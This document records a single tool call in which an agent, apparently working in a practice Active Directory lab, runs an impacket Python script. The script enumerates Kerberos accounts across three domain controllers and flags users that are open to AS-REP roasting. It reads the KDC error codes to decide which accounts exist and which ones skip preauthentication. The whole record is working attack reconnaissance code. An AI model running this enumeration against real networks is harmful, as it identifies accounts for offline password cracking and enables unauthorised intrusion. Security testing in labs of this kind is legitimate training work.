# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nfrom impacket.krb5.types import Principal\n\nusers=['administrator','guest','krbtgt','jon.snow','arya.stark','sansa.stark','bran.stark','rickon.stark','eddard.stark','catelyn.stark','robb.stark','brandon.stark','benjen.stark','lyanna.stark','robert.baratheon','cersei.lannister','jaime.lannister','tywin.lannister','tyrion.lannister','joffrey.baratheon','samwell.tarly','jeor.mormont','hodor','theon.greyjoy','roose.bolton','ramsay.bolton','petyr.baelish','varys','sandor.clegane','gregor.clegane','daenerys.targaryen','viserys.targaryen','khal.drogo','jorah.mormont','missandei','sql_svc','sqlservice','svc_mssql','vagrant']\nrealms=[('192.168.56.10','SEVENKINGDOMS.LOCAL'),('192.168.56.11','NORTH.SEVENKINGDOMS.LOCAL'),('192.168.56.12','ESSOS.LOCAL')]\nfor ip,realm in realms:\n    print('='*25, realm, '@', ip)\n    exists=[]; nopreauth=[]\n    for u in users:\n        try:\n            getKerberosTGT(Principal(u,''), '', realm, None, None, None, None, kdcHost=ip, requestPAC=False)\n            nopreauth.append(u)\n        except Exception as e:\n            code=None\n            try: code=e.getErrorCode()\n            except Exception: pass\n            if code==6: pass                 # C_PRINCIPAL_UNKNOWN\n            elif code==25: exists.append(u)  # PREAUTH_REQUIRED -\u003e account exists\n            elif code==23: pass              # C_PRINCIPAL_EXPIRED etc\n            else:\n                pass\n    print('  EXISTS(需预认证):', exists)\n    print('  NO_PREAUTH(可 AS-REP Roast):', nopreauth)\nPY","timeout":180},"identifier":"kerberos_user_enumeration"}
```

